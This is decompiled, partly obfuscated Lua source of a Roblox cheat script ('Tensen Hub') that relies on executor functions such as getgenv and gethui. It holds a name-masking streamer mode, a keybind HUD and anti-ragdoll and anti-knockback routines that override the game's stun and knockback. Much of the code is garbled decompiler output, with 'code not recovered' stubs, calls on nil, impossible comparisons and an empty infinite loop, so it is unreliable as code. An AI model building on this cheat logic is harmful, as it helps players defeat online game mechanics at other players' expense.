						local t28_50_1_1, t28_50_1_2, t28_50_1_3 = v_1()
						if t28_50_1_1 then
							s4_1 = t28_50_1_3
							continue
						end
						table.sort(s11, function(arg1, arg2)
							return #arg1.name > #arg2.name
						end)
						return s11
					end
					break
				end
			end
			table.sort(s11, function(arg1, arg2)
				return #arg1.name > #arg2.name
			end)
			return s11
		end
		local r6_5 = function(s15)
			if string.find(s15, "<", 1, true) then
				local s12 = {}
				local s5 = 1
				while true do
					local s2, s3 = string.find(s15, "<[^<>]*>", s5)
					if not (s2) then
						break
					end
					s12[#s12 + 1] = { s2, s3 }
					s5 = s3 + 1
				end
				if #s12 ~= 0 then
					return s12
				end
				if upv5 then
					return nil
				end
				return
			end
			return nil
		end
		local r8 = function(s25, s26, s27)
			if s25 then
				for _, s3 in ipairs(s25) do
					if s26 <= s3[2] and s3[1] <= s27 then
						return true
					end
				end
				return false
			end
			return false
		end
		local r13_1 = 502237300
		local r15 = function(s25, s26)
			local s1 = type(s25)
			r13_1 = 3187981287
			if s1 ~= "string" then
				return s25, false
			end
			if s25 ~= "" then
				local s2 = r13_1 + 172537078 == 492537420
				if not (#s25 > 500) then
					local s12 = string.lower(s25)
					r6_5(s25)
					local s5 = ipairs
					local s1_1 = r13_1 == 254009858
					local loopExit3 = nil
					local s0, adPlacements
					while true do
						if nil ~= "clock" then
							loopExit3 = 1
							break
						end
						(nil )(nil)
						bit32.bor("AddSlider", nil)
						local loopExit2
						local function updateAdPlacements()
							loopExit2 = nil
							while true do
								if nil <= nil then
									if nil <= nil then
										if nil <= nil then
											loopExit2 = 2
											break
										end
										continue
									end
									break
								end
								s0 = s5 ~= nil
								s5 = nil > 0.1
								if s5 <= nil then
									loopExit2 = 1
									break
								end
							end
							if loopExit2 == 1 then
								s1_1[s12] = 180
								s0 = nil + "nothing could be made - checking again in %ds - "
								if nil <= nil then
									if s26 <= s0 then
										return 2
									end
									loopExit3 = 1
									return 1
								end
								loopExit3 = 4
								return 1
							elseif loopExit2 == 2 then
								if s0 ~= nil then
									return 2
								end
								upv7[nil] = adPlacements
								if nil ~= "math" then
									return 2
								elseif nil ~= "haki" then
									return 2
								else
									adPlacements = upv123.AdPlacements
									s0 = s0(s1_1, s2)
									s2 = r13_1 + 172537078 == 492537420
									if #s25 > 500 then
										loopExit3 = 3
										return 1
									end
									s12 = string.lower(s25)
									r6_5(s25)
									s5 = ipairs
									s1_1 = r13_1 == 254009858
									return 2
								end
							else
								return 2
							end
						end
						if s0 <= nil then
							if nil ~= "Instance" then
								local loopExit = nil
								while true do
									if nil <= nil then
										if s0 == nil then
											if nil ~= 0 then
												continue
											end
											loopExit = 2
											break
										end
										break
									end
									loopExit = 1
									break
								end
								if loopExit == 1 then
									local exitBranch = updateAdPlacements()
									if exitBranch == 1 then
										break
									elseif exitBranch == 2 then
										continue
									end
								elseif loopExit == 2 then
									loopExit3 = 2
									break
								else
									continue
								end
							end
						else
							local exitBranch = updateAdPlacements()
							if exitBranch == 1 then
								break
							elseif exitBranch == 2 then
								continue
							end
						end
						break
					end
					if loopExit3 ~= 1 then
						if loopExit3 == 2 then
							return (nil + 2715541725)(nil, "sort")
						end
						if loopExit3 == 3 then
							return s25, false
						end
						if loopExit3 == 4 then
							if s0 >= nil then
								upv21[nil] = s0
								return nil, nil
							end
						else
							upv61 = nil
							if s0 >= nil then
								s1_1[s12] = 180
								error("code not recovered")
							end
						end
					end
					return nil, nil
				end
				return s25, false
			end
			return s25, false
		end
		r13_1 = 254009858
		local r17 = function()
			local s15 = {}
			local playerGui = upv2:FindFirstChild("PlayerGui")
			if playerGui then
				for _, s4_1 in ipairs(playerGui:GetChildren()) do
					if s4_1:IsA("LayerCollector") then
						s15[#s15 + 1] = s4_1
					end
				end
			end
			local s2_1 = ipairs
			local s3_1 = getgenv().StreamerCoreGuis or {}
			local s6, s7, s8 = s2_1(s3_1)
			while true do
				s15[#s15 + 1] = s3_1
				local loopExit2 = nil
				while true do
					local t56_61_1_1, t56_61_1_2, t56_61_1_3 = v_0()
					if not (t56_61_1_1) then
						break
					end
					local s2_3
					s2_3, s3_1 = pcall(function()
						return coreGui:FindFirstChild(t56_61_1_3)
					end)
					if s2_3 and s3_1 then
						loopExit2 = 1
						break
					end
				end
				if loopExit2 == 1 then
					continue
				end
				break
			end
			error("code not recovered")
		end
		local r18 = function()
			if false then
				return
			end
			local s12 = r5_2()
			if #s12 ~= 0 then
				local s7 = {}
				for _, s4_2 in ipairs(s12) do
					s7[#s7 + 1] = s4_2.low
				end
				local s3_1 = table.concat(s7, "~") ~= r9
				table.move(nil, 1, (nil).n, 252, nil)
				local t38_74_1_1, t38_74_1_2, t38_74_1_3 = v_0()
				if t38_74_1_1 then
					local s4_3 = t38_74_1_3
					while true do
						s7[#s7 + 1] = s4_3.low
						local t49_81_1_1, t49_81_1_2, t49_81_1_3 = v_0()
						if not (t49_81_1_1) then
							break
						end
						s4_3 = t49_81_1_3
					end
				end
				error("code not recovered")
			end
			getgenv().StreamerHidden = 0
		end
		local r20 = function()
			local s11 = 0
			for s4_1, s5_1 in pairs(r2) do
				pcall(function()
					if s4_1.Parent and s4_1.Text == s5_1.masked then
						s4_1.Text = s5_1.orig
						s11 += 1
						return
					end
				end)
			end
			r2 = setmetatable({}, { __mode = "k" })
			getgenv().StreamerHidden = 0
			return s11
		end
		local refreshStreamerMode = function()
			if getgenv().StreamerMode ~= true then
				if r11 then
					r11 = false
					local s2, s3_1 = pcall(r20)
					if s2 then
						if getgenv()["\223\248\254\233\237\225\233\254\192\227\235"] ~= false then
							s3_1 = s3_1 or 0
							return s2
						end
						return s2
					end
					return s2
				end
				return true
			end
			r11 = true
			return pcall(r18)
		end
		getgenv().RefreshStreamerMode = refreshStreamerMode
		while task.wait(getgenv().StreamerRate or 0.4) do
			if getgenv().StreamerMode ~= true then
				if r11 then
					r11 = false
					pcall(r20)
				end
			else
				r11 = true
				pcall(r18)
			end
		end
	end
end)(r22, "CoreGui", r131, r167))
task.spawn((function(upv2, upv3, upv4)
	return function(...)
		local userInputService = game:GetService("UserInputService")
		local textService = game:GetService("TextService")
		local r19 = {}
		r19.CardBg = Color3.fromRGB(24, 24, 24)
		r19.White = Color3.fromRGB(255, 255, 255)
		r19.TextGray = Color3.fromRGB(154, 154, 154)
		r19.TrackBg = Color3.fromRGB(43, 43, 43)
		r19.Accent = Color3.fromRGB(167, 200, 244)
		local r12 = Color3.fromRGB(105, 166, 124)
		local r13 = Color3.fromRGB(90, 90, 96)
		if getgenv().ShowKeybindHud == nil then
			getgenv().ShowKeybindHud = true
		end
		getgenv().KeybindHudLocked = getgenv().KeybindHudLocked == true
		getgenv().KeybindList = getgenv().KeybindList or {}
		local r23 = {
			LeftControl = "LCtrl",
			RightControl = "RCtrl",
			LeftShift = "LShift",
			RightShift = "RShift",
			LeftAlt = "LAlt",
			RightAlt = "RAlt",
			LeftSuper = "LWin",
			RightSuper = "RWin",
		}
		local t559_265_1_1 = bit32.band(232521794, 4294967295)
		local t559_265_2_1 = bit32.band(t559_265_1_1, 65535)
		local r6_1 = bit32.band(23976 * t559_265_2_1 + bit32.lshift(bit32.band(23976 * bit32.rshift(t559_265_1_1, 16) + 55823 * t559_265_2_1, 65535), 16), 4294967295)
		local t561_271_1_1 = bit32.band(bit32.bnot(232521794), 4294967295)
		local t561_271_2_1 = bit32.band(t561_271_1_1, 65535)
		local r2_1 = 3890961898 + 232521794 + r6_1 + bit32.band(23976 * t561_271_2_1 + bit32.lshift(bit32.band(23976 * bit32.rshift(t561_271_1_1, 16) + 55823 * t561_271_2_1, 65535), 16), 4294967295)
		r23.Backspace = "Bksp"
		r23.Return = "Enter"
		r23.Escape = "Esc"
		r23.Delete = "Del"
		r23.PageUp = "PgUp"
		r23.PageDown = "PgDn"
		r23.Insert = "Ins"
		r23.CapsLock = "Caps"
		local r25 = 417728250
		local r26 = function(s37)
			if typeof(s37) ~= "EnumItem" then
				return "None"
			end
			local name = s37.Name
			if name ~= "Unknown" then
				local s2 = r23[name]
				if s2 then
					return s2
				end
				return name
			end
			return "None"
		end
		local r27 = function(s23)
			if not getgenv().KeybindHudPos then
				local s1 = pcall
				local s4 = function()
					if type(isfile) ~= "function" then
						return
					end
					if not (isfile("Tensen Hub/keybinds.json")) then return end
					local t2 = upv3:JSONDecode(readfile("Tensen Hub/keybinds.json"))
					if type(t2) == "table" and tonumber(t2.X) and tonumber(t2.Y) then
						getgenv().KeybindHudPos = { X = tonumber(t2.X), Y = tonumber(t2.Y) }
						return
					end
					return
				end
				s1(s4)
				return getgenv().KeybindHudPos
			end
			if not (upv2 > 4225) then
				return getgenv().KeybindHudPos
			end
			while true do
			end
		end
		local r28 = function(s18, s19)
			getgenv().KeybindHudPos = { X = math.floor(s18), Y = math.floor(s19) }
			pcall(function()
				if type(writefile) ~= "function" then
					return
				end
				writefile("Tensen Hub/keybinds.json", upv3:JSONEncode(getgenv().KeybindHudPos))
			end)
		end
		local r30 = nil
		pcall(function()
			r30 = gethui()
		end)
		if not r30 then
			r30 = game:GetService("CoreGui")
		end
		local tensenKeybinds = r30:FindFirstChild("TensenKeybinds")
		if tensenKeybinds then
			tensenKeybinds:Destroy()
		end
		local screenGui = Instance.new("ScreenGui")
		screenGui.Name = "TensenKeybinds"
		screenGui.IgnoreGuiInset = true
		screenGui.ResetOnSpawn = false
		screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		screenGui.DisplayOrder = 6
		screenGui.Enabled = false
		if pcall(function()
			screenGui.Parent = r30
		end) then
		end
		screenGui.Parent = upv4:WaitForChild("PlayerGui")
		local r9_7 = function(s34, s35)
			local s6 = Instance.new(s34)
			for s2_1, s3_1 in pairs(s35) do
				if s2_1 ~= "Parent" then
					s6[s2_1] = s3_1
				end
			end
			s6.Parent = s35.Parent
			return s6
		end
		local r32 = function(s19, s20)
			r9_7("UICorner", { CornerRadius = UDim.new(0, s20), Parent = s19 })
		end
		local r33 = function(s24, s25, s26)
			local s1, s2 = pcall(function()
				return textService:GetTextSize(s24, s25, s26, Vector2.new(1000, 100))
			end)
			if s1 then
				local x = s2.X
				if x then
					return x
				end
			end
			return #s24 * s25 * 0.55
		end
		local r10 = UDim2.fromOffset
		local r5_3 = r9_7("Frame", {
			Name = "Panel",
			Active = true,
			BorderSizePixel = 0,
			BackgroundColor3 = r19.CardBg,
			BackgroundTransparency = 0.08,
			Position = r10(18, 300),
			Size = r10(150, 60),
			ZIndex = 2,
			Parent = screenGui,
		})
		r32(r5_3, 6)
		local r800001_1 = r2_1
		local r10_1 = r9_7("UIStroke", { Color = r19.Accent, Transparency = 0.75, Thickness = 1, Parent = r5_3 })
		local r2_2 = r2_1 + 93817621
		local r11 = r9_7("Frame", {
			BackgroundColor3 = r19.Accent,
			BorderSizePixel = 0,
			Size = UDim2.new(0, 3, 1, 0),
			ZIndex = 3,
			Parent = r5_3,
		})
		r32(r11, 2)
		local r8_1 = { BackgroundTransparency = 1, Font = Enum.Font.GothamBold }
		r25 = bit32.bxor(r25, 346653643)
		r8_1.Text = "KEYBINDS"
		r8_1.TextSize = 10
		r8_1.TextColor3 = r19.TextGray
		r8_1.TextXAlignment = Enum.TextXAlignment.Left
		r8_1.Position = UDim2.fromOffset(12, 6)
		local r800002_2 = 29987082 - r2_2
		r8_1.Size = UDim2.new(1, -12 * 2, 0, 12)
		r8_1.ZIndex = 3
		r8_1.Parent = r5_3
		local r6_5 = r9_7("TextLabel", r8_1)
		local r17 = {}
		local r18 = function(s20)
			local s1 = r17[s20]
			if s1 then
				return s1
			end
			local s7 = {
				BackgroundTransparency = 1,
				ZIndex = 3,
				Position = UDim2.fromOffset(12, 22 + (s20 - 1) * 19),
			}
			local s6 = UDim2.new
			local t276_29_1_1 = bit32.band(nil, 4294967295)
			local t276_29_2_1 = bit32.band(nil, 4294967295)
			local t276_29_3_1 = bit32.band(t276_29_1_1, 65535)
			local t276_29_4_1 = bit32.rshift(t276_29_1_1, 16)
			local t276_29_5_1 = bit32.band(t276_29_2_1, 65535)
			local s800002 = bit32.band(t276_29_3_1 * t276_29_5_1 + bit32.lshift(bit32.band(t276_29_3_1 * bit32.rshift(t276_29_2_1, 16) + t276_29_4_1 * t276_29_5_1, 65535), 16), 4294967295)
			s7.Size = s6(1, -12 * 2, 0, 19)
			s7.Parent = r5_3
			local s1_1 = r9_7("Frame", s7)
			local s2 = r9_7("Frame", {
				BackgroundColor3 = r19.TrackBg,
				BorderSizePixel = 0,
				Position = UDim2.fromOffset(0, 1),
				Size = UDim2.fromOffset(26, 15),
				ZIndex = 4,
				Parent = s1_1,
			})
			r32(s2, 4)
			local s7_1 = {
				BackgroundTransparency = 1,
				Font = Enum.Font.GothamBold,
				Text = "",
				TextSize = 10,
				TextColor3 = r19.White,
				Size = UDim2.fromScale(1, 1),
				ZIndex = 5,
			}
			bit32.rshift(s800002, 10)
			s7_1.Parent = s2
			r9_7("TextLabel", s7_1)
			error("code not recovered")
		end
		local r34 = function()
			local absoluteSize = screenGui.AbsoluteSize
			if absoluteSize.X > 10 and absoluteSize.Y > 10 then
				return absoluteSize
			end
			local currentCamera = workspace.CurrentCamera
			if currentCamera and currentCamera["{DHZ]B_Y~DWH"].X > 10 then
				return currentCamera["{DHZ]B_Y~DWH"]
			end
			return Vector2.new(1280, 720)
		end
		local r35 = 428010605
		local r37 = function()
			local s14 = r34()
			local absoluteSize = r5_3.AbsoluteSize
			if absoluteSize.X < 10 then
				return
			end
			if absoluteSize.Y < 10 then
				return
			end
			local s3 = math.clamp(r5_3.Position.X.Offset, 0, math.max(0, s14.X - absoluteSize.X))
			local s9 = s14.Y - absoluteSize.Y
			local s4 = math.clamp(r5_3.Position.Y.Offset, 0, math.max(0, s9))
			if s3 ~= r5_3.Position.X.Offset then
				while true do
					if UDim2.fromOffset(s3, s4) <= s9 then
						return
					elseif s4 == r5_3.Position.Y.Offset then
						break
					end
				end
			elseif s4 ~= r5_3.Position.Y.Offset then
				while not (UDim2.fromOffset(s3, s4) <= s9) do
					if s4 == r5_3.Position.Y.Offset then
						return
					end
				end
				return
			end
		end
		local r38 = r800002_2 + 819657157
		local r40 = function()
			return 18, math.floor(r34().Y * 0.35)
		end
		local r7_2 = getgenv()
		r38 = bit32.bxor(r38, 24050723)
		r7_2.ResetKeybindHudPos = function()
			local s4, s5 = r40()
			r5_3.Position = UDim2.fromOffset(s4, s5)
			r28(s4, s5)
			return s4, s5
		end
		local r8_2 = r27(r800001_1 + 4103351951)
		r35 = bit32.bxor(r35, 186894779)
		if r8_2 then
			r5_3.Position = UDim2.fromOffset(r8_2.X, r8_2.Y)
		else
			local r15, r16 = r40()
			r5_3.Position = UDim2.fromOffset(r15, r16)
		end
		local r14_1 = function()
			local state = 1
			local s2, s16, s800002, tensenUILib, s6, s3, cardBg, white, textGray, trackBg, accent, s2_1, s25, s7, s15, s4_1, s5_2, s27, s9, s11, s12, s9_1, s6_1, s9_3, s6_4, s9_4, s6_5, s9_5, s6_6, s9_6, s3_2, s4_2, s3_3, s4_3, s3_6, s13, s4_4, s3_4
			while true do
				local function sharedStep4()
					local s8_1
					s8_1, s9_1 = pcall(s5_2.state)
					s12 = nil
					if s8_1 then
						s12 = s9_1 == true
					end
				end
				local function chooseNextState11()
					s3_2 = #s16 + 1
					s4_2 = #r17
					if 1 <= 0 then
						if s3_2 >= s4_2 then
							s3_3 = r17[s3_2].holder
							s4_3 = s2_1 + s800002
							s3_6 = s3_2
							state = 64
						else
							if s25 then
								s13 = 14
							else
								s13 = 0
							end
							s4_4 = #s16
							s3_4 = 1
							if 1 <= 0 then
								if s3_4 >= s4_4 then
									state = 76
								else
									state = 80
								end
							else
								if s3_4 <= s4_4 then
									state = 76
								else
									state = 80
								end
							end
						end
					else
						if s3_2 <= s4_2 then
							s3_3 = r17[s3_2].holder
							s4_3 = s2_1 + s800002
							s3_6 = s3_2
							state = 64
						else
							if s25 then
								s13 = 14
							else
								s13 = 0
							end
							s4_4 = #s16
							s3_4 = 1
							if 1 <= 0 then
								if s3_4 >= s4_4 then
									state = 76
								else
									state = 80
								end
							else
								if s3_4 <= s4_4 then
									state = 76
								else
									state = 80
								end
							end
						end
					end
				end
				if state == 1 then
					s2 = 354404402
					s16 = getgenv().KeybindList
					local function sharedStep5()
						s3 = r19
						if s6 then
							s3 = r19
							if tensenUILib.Themes[s6] then
								s3 = tensenUILib.Themes[s6]
							end
						end
					end
					if s16 then
						s800002 = 6799512
						if getgenv().ShowKeybindHud == false then
							screenGui.Enabled = false
							return
						else
							if #s16 ~= 0 then
								screenGui.Enabled = true
								tensenUILib = getgenv().TensenUILib
								if tensenUILib then
									s6 = tensenUILib.GetTheme
									if s6 then
										s6 = tensenUILib:GetTheme()
									end
									s3 = r19
									if tensenUILib.Themes then
										sharedStep5()
									end
								else
									s3 = r19
								end
								state = 21
							else
								screenGui.Enabled = false
								return
							end
						end
					else
						s16 = {}
						s800002 = 6799512
						if getgenv().ShowKeybindHud == false then
							screenGui.Enabled = false
							return
						else
							if #s16 ~= 0 then
								screenGui.Enabled = true
								tensenUILib = getgenv().TensenUILib
								if tensenUILib then
									s6 = tensenUILib.GetTheme
									if s6 then
										s6 = tensenUILib:GetTheme()
									end
								else
									s6 = tensenUILib
								end
								s3 = r19
								if tensenUILib then
									s3 = r19
									if tensenUILib.Themes then
										sharedStep5()
									end
								end
								state = 21
							else
								screenGui.Enabled = false
								return
							end
						end
					end
				elseif state == 21 then
					cardBg = s3.CardBg
					if not (cardBg) then
						cardBg = r19.CardBg
						s2 = s2 + 354404402 - 354404402
					end
					white = s3.White
					if not (white) then
						white = r19.White
					end
					textGray = s3.TextGray
					if not (textGray) then
						textGray = r19.TextGray
					end
					trackBg = s3.TrackBg
					if not (trackBg) then
						trackBg = r19.TrackBg
					end
					accent = s3.Accent
					if not (accent) then
						accent = r19.Accent
					end
					r5_3.BackgroundColor3 = cardBg
					r10_1.Color = accent
					r11.BackgroundColor3 = accent
					r6_5.TextColor3 = textGray
					s2_1 = s2 + s800002
					s25 = false
					local s3_1, s4, s5_1 = ipairs(s16)
					s7 = 26
					s15 = 40
					if v_1() then
						local t278_656_1 = t278_656_1
						s4_1 = t278_656_1[2]
						s5_2 = t278_656_1[3]
						s27 = r18(s4_1)
						local s8
						s8, s9 = pcall(s5_2.key)
						if s8 then
							if not (s9) then
								s9 = nil
							end
						else
							s9 = nil
						end
						s11 = r26(s9)
						s12 = nil
						if s5_2.state then
							sharedStep4()
						end
						s27.key.Text = s11
						s27.name.Text = tostring(s5_2.name)
						s6_1 = s27.name
						if s12 == false then
							s9_3 = textGray or white
						else
							s9_3 = white
						end
						s6_1.TextColor3 = s9_3
						s6_4 = s27.chip
						if s12 == true then
							s9_4 = accent or trackBg
						else
							s9_4 = trackBg
						end
						s6_4.BackgroundColor3 = s9_4
						s6_5 = s27.key
						if s12 == true then
							s9_5 = cardBg or white
						else
							s9_5 = white
						end
						s6_5.TextColor3 = s9_5
						s27.dot.Visible = s12 ~= nil
						s6_6 = s27.dot
						if s12 then
							s2_1 = s2_1 + 246837961 - 246837961
							s9_6 = r12 or r13
						else
							s9_6 = r13
						end
						state = 54
					else
						chooseNextState11()
					end
				elseif state == 54 then
					s6_6.BackgroundColor3 = s9_6
					if s12 ~= nil then
						s25 = true
					end
					s27.holder.Visible = true
					s27.holder.Position = UDim2.fromOffset(12, 22 + (s4_1 - 1) * 19)
					s7 = math.max(s7, r33(s11, 10, Enum.Font.GothamBold) + 12)
					s15 = math.max(s15, r33(s27.name.Text, 11, Enum.Font.Gotham))
					if v_1() then
						local t278_656_1 = t186_1365_1
						s4_1 = t278_656_1[2]
						s5_2 = t278_656_1[3]
						s27 = r18(s4_1)
						local s8
						s8, s9 = pcall(s5_2.key)
						if s8 then
							if not (s9) then
								s9 = nil
							end
						else
							s9 = nil
						end
						s11 = r26(s9)
						s12 = nil
						if s5_2.state then
							sharedStep4()
						end
						s27.key.Text = s11
						s27.name.Text = tostring(s5_2.name)
						s6_1 = s27.name
						if s12 == false then
							s9_3 = textGray or white
						else
							s9_3 = white
						end
						s6_1.TextColor3 = s9_3
						s6_4 = s27.chip
						if s12 == true then
							s9_4 = accent or trackBg
						else
							s9_4 = trackBg
						end
						s6_4.BackgroundColor3 = s9_4
						s6_5 = s27.key
						if s12 == true then
							s9_5 = cardBg or white
						else
							s9_5 = white
						end
						s6_5.TextColor3 = s9_5
						s27.dot.Visible = s12 ~= nil
						s6_6 = s27.dot
						if s12 then
							s2_1 = s2_1 + 246837961 - 246837961
							s9_6 = r12 or r13
						else
							s9_6 = r13
						end
						state = 54
					else
						chooseNextState11()
					end
				elseif state == 64 then
					s3_3.Visible = false
					s2_1 = s4_3 - 6799512
					local function chooseNextState12()
						if s25 then
							s13 = 14
						else
							s13 = 0
						end
						s4_4 = #s16
						s3_4 = 1
						if 1 <= 0 then
							if s3_4 >= s4_4 then
								state = 76
							else
								state = 80
							end
						else
							if s3_4 <= s4_4 then
								state = 76
							else
								state = 80
							end
						end
					end
					if R_1 <= 0 then
						if v_1 >= q_1 then
							s3_6 = v_1
							s3_3 = r17[s3_6].holder
							s4_3 = s2_1 + s800002
							s3_6 = s3_6
							state = 64
						else
							chooseNextState12()
						end
					else
						if v_1 <= q_1 then
							s3_6 = v_1
							s3_3 = r17[s3_6].holder
							s4_3 = s2_1 + s800002
							s3_6 = s3_6
							state = 64
						else
							chooseNextState12()
						end
					end
				elseif state == 76 then
					while true do
						local s9_2 = r17[s3_4]
						s9_2.chip.Size = UDim2.fromOffset(s7, 15)
						s9_2.name.Position = UDim2.fromOffset(s7 + 8, 0)
						s9_2.name.Size = UDim2.new(1, -(s7 + 8 + s13), 1, 0)
						if R_1 <= 0 then
							if not (v_1 >= q_1) then
								state = 80
								break
							else
								s3_4 = v_1
							end
						else
							if not (v_1 <= q_1) then
								state = 80
								break
							else
								s3_4 = v_1
							end
						end
					end
				elseif state == 80 then
					r5_3.Size = UDim2.fromOffset(12 * 2 + s7 + 8 + s15 + s13, 22 + #s16 * 19 + 6)
					r37()
					return
				end
			end
		end
		local r15_1 = false
		local r16_1 = nil
		local r27_1 = nil
		local inputBegan = r5_3.InputBegan
		local connect = inputBegan.Connect
		connect(inputBegan, function(s27)
			if getgenv().KeybindHudLocked == true then return end
			if s27.UserInputType ~= Enum.UserInputType["Omwqg@wvvml3"] and s27.UserInputType ~= Enum.UserInputType.Touch then
				return
			end
			local position = s27.Position
			local position2 = r5_3.Position
			r15_1 = true
			r16_1 = position
			r27_1 = position2
			s27.Changed:Connect(function()
				if s27.UserInputState == Enum.UserInputState.End and r15_1 then
					r15_1 = false
					r28(r5_3.Position.X.Offset, r5_3.Position.Y.Offset)
					return
				end
			end)
			return
		end)
		userInputService.InputChanged:Connect(function(s14)
			if not (r15_1) then return end
			if s14.UserInputType ~= Enum.UserInputType.MouseMovement and s14.UserInputType ~= Enum.UserInputType.Touch then
				return
			end
			local s2 = s14.Position - r16_1
			r5_3.Position = UDim2.fromOffset(r27_1.X.Offset + s2.X, r27_1.Y.Offset + s2.Y)
			r37()
			return
		end)
		getgenv().RefreshKeybindHud = function()
			return pcall(r14_1)
		end
		local r42_2 = function(s4)
			local s2 = ipairs
			local s10 = getgenv().KeybindList
			s10 = s10 or {}
			for _, s8 in s2(s10) do
				local s10_1, s11 = pcall(s8.key)
				if s10_1 then
					if s11 ~= s4 then
						continue
					end
					return true
				end
			end
			return false
		end
		userInputService.InputBegan:Connect(function(s23, arg2)
			if arg2 then
				return
			end
			if getgenv().ShowKeybindHud == false then return end
			if s23.UserInputType ~= Enum.UserInputType.Keyboard then
				return
			end
			if r42_2(s23.KeyCode) then
				pcall(r14_1)
				task.defer(function()
					pcall(r14_1)
				end)
				error("code not recovered")
			end
			return
		end)
		pcall(r14_1)
		while task.wait(0.25) do
			pcall(r14_1)
		end
	end
end)("CoreGui", r136, r22))
getgenv().ScriptOwnsMovement = (function(upv1)
	return function(r36, r37)
		if r36 then
			if r37 then
				if r37.Health > 0 then
					if upv1 and upv1.Enabled then
						return true
					end
					for _, r3_1 in ipairs(r36:GetChildren()) do
						if not r3_1:IsA("BodyVelocity") and not r3_1:IsA("BodyGyro") then
							continue
						end
						local name = r3_1.Name
						if string.sub(name, 1, 3) ~= "KD_" then
							if string.sub(name, 1, 3) ~= "BM_" then
								if string.find(name, "EvadeVelocity", 1, true) then
									return true
								end
								if name ~= "LowHPHoverVelocity" then
									continue
								end
								return true
							end
							return true
						end
						return true
					end
					return false
				end
				return false
			end
			return false
		end
		return false
	end
end)(r69)
getgenv().AntiRagdollScanRate = getgenv().AntiRagdollScanRate or 0.2
getgenv().AntiKnockMaxSpeed = getgenv().AntiKnockMaxSpeed or 80
getgenv().RagdollClientKills = getgenv().RagdollClientKills or 0
r800002_23 = bit32.bor(r800002_22, 2668650191)
getgenv().RagdollsCleared = getgenv().RagdollsCleared or 0
getgenv().StunsCleared = getgenv().StunsCleared or 0
getgenv().KnockbacksKilled = getgenv().KnockbacksKilled or 0
getgenv().isScriptMover = function(...)
	if (getgenv().ScriptMoverNames or {})[r14] then
		return true
	end
	local r3 = string.sub(r14, 1, 3) == "KD_"
	if r3 then
		return r3
	end
	return string.sub(r14, 1, 3) == "BM_"
end
local r3_172 = function(...)
	local function getKnockbacksKilled(r5_28, r12_1)
		return getgenv(), getgenv().KnockbacksKilled or 0
	end
	do
		local r67, r132, r22, r31, walkSpeed
		local function fn92(...)
			local state = 1
			local r6, r11, Character, HumanoidRootPart, Humanoid, r12, r13_1, r2_9, r13_2, r2_10, r13, r2_11, Stun7, Ragdoll4, r2_17, Ragdoll_Client, Ragdoll3, r2_14, r2_20, r2_22, Ragdoll, r2_19, Ragdoll2, r2_23, assemblyLinearVelocity, r4_55, r5_28, r12_1, r12_2, r4_74
			while true do
				local function fab_6()
					return function()
						if Character:GetAttribute("Ragdoll") ~= true then
							return
						end
						Character:SetAttribute("Ragdoll", false)
					end
				end
				local function fab_12()
					return function()
						if Character:GetAttribute("Stun") ~= true then
							return
						end
						Character:SetAttribute("Stun", false)
					end
				end
				local function getState()
					if Humanoid.PlatformStand then
						Humanoid.PlatformStand = false
					end
					if not Humanoid.AutoRotate then
						Humanoid.AutoRotate = true
					end
					while true do
						Humanoid:GetState()
						Humanoid.AutoRotate = true
					end
				end
				local function chooseNextState13()
					local t107_2125_1, t107_2125_1_2, t107_2125_1_3 = v_1()
					if t107_2125_1 then
						r4_55 = t107_2125_1_3
						if r4_55:IsA("BodyVelocity") or r4_55:IsA("BodyThrust") or r4_55:IsA("BodyForce") or r4_55:IsA("BodyPosition") then
							state = 265
						else
							state = 249
						end
					else
						state = 293
					end
				end
				local function getState2()
					pcall(function()
						if Humanoid.PlatformStand then
							Humanoid.PlatformStand = false
						end
						if not Humanoid.AutoRotate then
							Humanoid.AutoRotate = true
						end
						while true do
							Humanoid:GetState()
							Humanoid.AutoRotate = true
						end
					end)
				end
				local function run__astra_forgen()
					walkSpeed = Humanoid.WalkSpeed
					if r12 then
						return 3
					end
					local r11_1 = tonumber(getgenv().AntiKnockMaxSpeed) or 80
					assemblyLinearVelocity = HumanoidRootPart.AssemblyLinearVelocity
					if not (r11_1 < Vector3.new(assemblyLinearVelocity.X, 0, assemblyLinearVelocity.Z).Magnitude) then
						return 3
					end
					local r2_15, r3_22, r4_39 = ipairs(HumanoidRootPart:GetChildren())
					local ok, key, value = __astra_forgen(r2_15, r3_22, r4_39)()
					if ok then
						r4_55 = value
						if r4_55:IsA("BodyVelocity") then
							state = 222
						else
							if r4_55:IsA("BodyThrust") then
								state = 222
							else
								state = 247
							end
						end
					else
						state = 293
					end
				end
				local function run__astra_forgen2()
					if r12 then
						return 3
					end
					pcall(function()
						Humanoid.WalkSpeed = walkSpeed
					end)
					local r11_1 = tonumber(getgenv().AntiKnockMaxSpeed) or 80
					assemblyLinearVelocity = HumanoidRootPart.AssemblyLinearVelocity
					if not (r11_1 < Vector3.new(assemblyLinearVelocity.X, 0, assemblyLinearVelocity.Z).Magnitude) then
						return 3
					end
					local r2_15, r3_22, r4_39 = ipairs(HumanoidRootPart:GetChildren())
					local ok, key, value = __astra_forgen(r2_15, r3_22, r4_39)()
					if ok then
						r4_55 = value
						if r4_55:IsA("BodyVelocity") then
							state = 222
						else
							if r4_55:IsA("BodyThrust") then
								state = 222
							else
								state = 247
							end
						end
					else
						state = 293
					end
				end
				if state == 1 then
					r6 = getgenv().AntiRagdoll == true
					r11 = getgenv().AntiKnockback == true
					if not (r6 or r11) then
						return
					end
					Character = r132.Character
					if not Character then
						return
					end
					HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
					Humanoid = Character:FindFirstChildOfClass("Humanoid")
					if not HumanoidRootPart then
						return
					end
					if not Humanoid then
						return
					end
					if Humanoid.Health <= 0 then
						return
					end
					r12 = false
					local scriptOwnsMovement = getgenv().ScriptOwnsMovement
					if type(scriptOwnsMovement) ~= "function" then
						if r12 then
							state = 63
						elseif r22 then
							state = 38
						else
							state = 63
						end
					else
						r12 = scriptOwnsMovement(HumanoidRootPart, Humanoid) == true
						if r12 then
							state = 14
						elseif r22 then
							state = 38
						else
							state = 14
						end
					end
				elseif state == 63 then
					local r2_2 = tick()
					r13 = r2_2 >= r31
					if r13 then
						local antiRagdollScanRate = getgenv().AntiRagdollScanRate
						if antiRagdollScanRate then
							r31 = r2_2 + antiRagdollScanRate
							if r6 then
								state = 110
							else
								state = 68
							end
						else
							r31 = r2_2 + 0.2
							if r6 then
								state = 110
							elseif r11 then
								local Stun6 = Character:FindFirstChild("Stun")
								if Stun6 then
									r2_11 = Stun6
									state = 75
								else
									r2_11 = r132:FindFirstChild("Stun")
									if r2_11 then
										state = 75
									else
										state = 79
									end
								end
